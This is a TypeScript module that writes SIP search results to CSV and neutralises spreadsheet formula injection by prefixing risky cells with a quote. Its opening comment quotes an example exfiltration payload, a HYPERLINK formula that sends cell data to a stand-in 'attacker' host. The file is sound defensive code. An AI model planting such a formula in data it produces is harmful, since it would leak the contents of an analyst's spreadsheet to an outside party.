// A spreadsheet runs a cell that starts with one of these as a formula. Search
// results are SIP headers and payloads written by whoever sent the packet, so
// a From header of `=HYPERLINK("http://attacker/?"&A1,"x")` would run on the
// analyst's machine when the export is opened.
const FORMULA_START = /^[=+\-@\t\r]/
// "+4915112345678" and "-12.5" start with a formula character and are not
// formulas.
const PLAIN_NUMBER = /^[+-]?\d+(\.\d+)?$/

/** Text of one cell, made safe to open in a spreadsheet. */
export function csvText(value: unknown): string {
  if (value == null) return ''
  const text = typeof value === 'object' ? JSON.stringify(value) : String(value)
  if (FORMULA_START.test(text) && !PLAIN_NUMBER.test(text)) return `'${text}`
  return text
}

/** One quoted CSV cell. */
export function csvCell(value: unknown): string {
  return `"${csvText(value).replaceAll('"', '""')}"`
}

/** A CSV document: one header line, then one line per row. */
export function toCsv(header: readonly string[], rows: readonly (readonly unknown[])[]): string {
  return [header, ...rows].map((cells) => cells.map(csvCell).join(',')).join('\n')
}
